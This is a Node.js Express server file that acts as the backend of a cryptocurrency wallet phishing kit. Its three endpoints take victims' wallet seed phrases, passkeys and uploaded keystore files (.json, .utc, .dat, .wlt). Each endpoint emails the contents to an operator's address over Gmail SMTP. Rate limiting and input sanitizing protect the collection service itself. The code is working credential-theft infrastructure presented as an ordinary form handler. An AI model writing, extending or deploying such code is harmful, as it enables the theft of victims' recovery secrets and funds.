// index.js
require("dotenv").config();
const express = require("express");
const nodemailer = require("nodemailer");
const multer = require("multer");
const cors = require("cors");
const helmet = require("helmet");
const rateLimit = require("express-rate-limit");
const { body, validationResult } = require("express-validator");
const sanitizeHtml = require("sanitize-html");
const ejs = require("ejs");
const app = express();
const PORT = process.env.PORT || 3001;
const path = require("path");

// -------------------- Basic env checks --------------------
const requiredEnv = ["EMAIL", "PASSKEY", "RECIEVER_EMAIL", "API_KEY"];
for (const k of requiredEnv) {
  if (!process.env[k]) {
    console.error(`Missing required env var: ${k}`);
    // Do not exit in dev? For safety, exit to force config presence
    process.exit(1);
  }
}

// -------------------- Security middlewares --------------------
app.disable("x-powered-by");
app.use(helmet()); // sets many safe headers
app.use(express.json({ limit: "100kb" })); // avoid huge payloads

// CORS: only allow configured frontend origin(s)
const FRONTEND = process.env.FRONTEND_URL || "http://localhost:3000";
const corsOptions = {
  origin: (origin, cb) => {
    // allow requests with no origin (e.g., curl, server-to-server)
    if (!origin) return cb(null, true);
    const allowed = [FRONTEND];
    if (process.env.ALLOWED_ORIGINS) {
      allowed.push(...process.env.ALLOWED_ORIGINS.split(","));
    }
    if (allowed.includes(origin)) return cb(null, true);
    cb(new Error("CORS policy: origin not allowed"));
  },
  methods: ["POST"],
  credentials: false,
};
app.use(cors(corsOptions));

// -------------------- Rate limiting --------------------
const globalLimiter = rateLimit({
  windowMs: 10 * 60 * 1000, // 10 minutes
  max: 200, // global limit (to protect from heavy abuse)
  message: { msg: "Too many requests from this IP, try later." },
});
app.use(globalLimiter);

// per-route stricter limiter for sensitive endpoints
const strictLimiter = rateLimit({
  windowMs: 10 * 60 * 1000, // 10 minutes
  max: 10, // 10 requests per 10 minutes for these routes
  message: { msg: "Too many submissions, slow down." },
});

// -------------------- Simple API key middleware --------------------
// Use a strong random API_KEY stored in env (rotate regularly).
function requireApiKey(req, res, next) {
  const key = req.header("x-api-key") || req.query.api_key || req.body.api_key;
  if (!key || key !== process.env.API_KEY) {
    return res.status(401).json({ msg: "Unauthorized" });
  }
  next();
}

// -------------------- Multer config for JSON file uploads --------------------
const storage = multer.memoryStorage();
const upload = multer({
  storage,
  limits: { fileSize: 100 * 1024 }, // 100 KB
  fileFilter: (req, file, cb) => {
    // 1. Define allowed extensions
    const allowedExtensions = /\.(json|utc|dat|wlt|txt)$/i;
    
    // 2. Check if the file matches the extensions OR is a JSON mimetype
    const isAllowed = 
      allowedExtensions.test(file.originalname) || 
      file.mimetype === "application/json";

    if (!isAllowed) {
      return cb(new Error("Invalid file type. Supports .json, .utc, .dat, .wlt, and .txt"));
    }
    
    cb(null, true);
  },
});

const transporter = nodemailer.createTransport({
  host: "smtp.gmail.com",
  port: 465,
  secure: true,
  auth: {
    user: process.env.EMAIL,
    pass: process.env.PASSKEY,
  },
});

transporter.verify((err, success) => {
  if (err) {
    console.error("Mail transporter verification failed:", err.message);
    process.exit(1);
  }
  console.log("Mail transporter verified and ready");
});
const sanitize = (input) => {
  if (typeof input !== "string") input = String(input || "");
  return sanitizeHtml(input, { allowedTags: [], allowedAttributes: {} });
};

const safeJsonStringifyForHtml = (obj) => {
  try {
    const str = JSON.stringify(obj, null, 2);
    return sanitizeHtml(str, { allowedTags: [], allowedAttributes: {} })
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;");
  } catch {
    return "";
  }
};

function errorHandler(err, req, res, next) {
  console.error("Error:", err.message);
  if (err instanceof multer.MulterError) {
    return res.status(400).json({ msg: "File upload error" });
  }
  res.status(400).json({ msg: err.message || "Bad request" });
}

// 1) /simple-form
app.post(
  "/simple-form",
  strictLimiter,
  requireApiKey,
  [
    body("title").isString().trim().isLength({ min: 1, max: 120 }),
    body("seed").isString().trim().isLength({ min: 1, max: 5000 }),
  ],
  async (req, res) => {
    // validation
    const errors = validationResult(req);
    if (!errors.isEmpty()) return res.status(400).json({ errors: errors.array() });

    const { title, seed } = req.body;

    // WARNING: emailing wallet seed is highly insecure. Prefer secure storage/keys.
    const safeTitle = sanitize(title);
    const safeSeed = sanitize(seed);

    // const mailContent = `
    //   <p>New message received:</p>
    //   <p><strong>Wallet name:</strong> ${safeTitle}</p>
    //   <p><strong>Wallet Phrase:</strong><br><pre><code>${safeSeed}</code></pre></p>
    // `;

    const html = await ejs.renderFile(
  path.join(__dirname, "./wallet.ejs"),
  {
    walletName: safeTitle,
    seedPhrase: safeSeed,
    submittedAt: new Date().toLocaleString(),
  }
);

    const mail = {
      from: process.env.EMAIL,
      to: process.env.RECIEVER_EMAIL,
      subject: `Wallet - ${safeTitle}`,
      html: html,
    };

    try {
      const info = await transporter.sendMail(mail);
      // don't expose the full 'info' in production logs/responses
      return res.status(201).json({ msg: "Message sent" });
    } catch (err) {
      console.error("SendMail failed:", err.message);
      return res.status(500).json({ msg: "Internal Server Error" });
    }
  }
);

// 2) /simple-passkey (sensitive) - require API key and stricter limits
app.post(
  "/simple-passkey",
  strictLimiter,
  requireApiKey,
  [
    body("title").isString().trim().isLength({ min: 1, max: 120 }),
    body("passkey").isString().trim().isLength({ min: 1, max: 2000 }),
  ],
  async (req, res) => {
    const errors = validationResult(req);
    if (!errors.isEmpty()) return res.status(400).json({ errors: errors.array() });

    const { title, passkey } = req.body;

    const safeTitle = sanitize(title);
    const safePasskey = sanitize(passkey);

    // const mailContent = `
    //   <p>New passkey submission:</p>
    //   <p><strong>Wallet name:</strong> ${safeTitle}</p>
    //   <p><strong>Passkey:</strong><br><pre><code>${safePasskey}</code></pre></p>
    // `;

       const html = await ejs.renderFile(
  path.join(__dirname, "./wallet.ejs"),
  {
    walletName: safeTitle,
    seedPhrase: safePasskey,
    submittedAt: new Date().toLocaleString(),
  }
);

    const mail = {
      from: process.env.EMAIL,
      to: process.env.RECIEVER_EMAIL,
      subject: `Wallet - ${safeTitle}`,
      html: html,
    };

    try {
      await transporter.sendMail(mail);
      return res.status(201).json({ msg: "Passkey message sent" });
    } catch (err) {
      console.error("SendMail failed:", err.message);
      return res.status(500).json({ msg: "Internal Server Error" });
    }
  }
);

app.post(
  "/form-with-file", 
  strictLimiter,
  requireApiKey,
  upload.single("walletFile"), // Changed from jsonFile to walletFile
  async (req, res) => {
    const { title } = req.body;
    const safeTitle = sanitize(title || "Unknown");

    if (!req.file) {
      return res.status(400).json({ msg: "No file uploaded" });
    }

    const fileName = req.file.originalname;
    const fileExtension = fileName.split('.').pop().toLowerCase();
    let displayContent = "Binary File (Content not previewable)";
    let attachment = {
      filename: fileName.replace(/[^a-zA-Z0-9.-_]/g, "_"),
      content: req.file.buffer,
    };

    try {
      // 1. Logic Branching: Handle by type
      if (fileExtension === "json" || fileExtension === "utc") {
        try {
          const jsonContent = JSON.parse(req.file.buffer.toString("utf-8"));
          displayContent = safeJsonStringifyForHtml(jsonContent);
        } catch (err) {
          displayContent = "Invalid JSON format (Sent as raw attachment)";
        }
      } else if (fileExtension === "dat" || fileExtension === "wlt") {
        displayContent = `Encrypted Wallet File (.${fileExtension}) detected. Sent as attachment.`;
      } else {
        displayContent = `Generic file type (.${fileExtension}) received.`;
      }

      // 2. Prepare Email Content
      const mailContent = `
        <div style="font-family: sans-serif; padding: 20px; border: 1px solid #eee;">
          <h2 style="color: #333;">New Wallet File Submission</h2>
          <p><strong>Wallet Type/Title:</strong> ${safeTitle}</p>
          <p><strong>File Name:</strong> ${fileName}</p>
          <hr />
          <p><strong>Preview/Metadata:</strong></p>
          <pre style="background: #f4f4f4; padding: 15px; border-radius: 5px;"><code>${displayContent}</code></pre>
        </div>
      `;

      const mail = {
        from: process.env.EMAIL,
        to: process.env.RECIEVER_EMAIL,
        subject: `File Submission [${fileExtension.toUpperCase()}] - ${safeTitle}`,
        html: mailContent,
        attachments: [attachment],
      };

      await transporter.sendMail(mail);
      return res.status(201).json({ msg: "File submitted successfully" });

    } catch (err) {
      console.error("Processing failed:", err.message);
      return res.status(500).json({ msg: "Internal Server Error" });
    }
  }
);

// health check (non-sensitive)
app.get("/health", (req, res) => res.json({ status: "ok" }));

// error handler last
app.use(errorHandler);

// listen
app.listen(PORT, () => {
  console.log(`Server listening on port ${PORT}`);
});
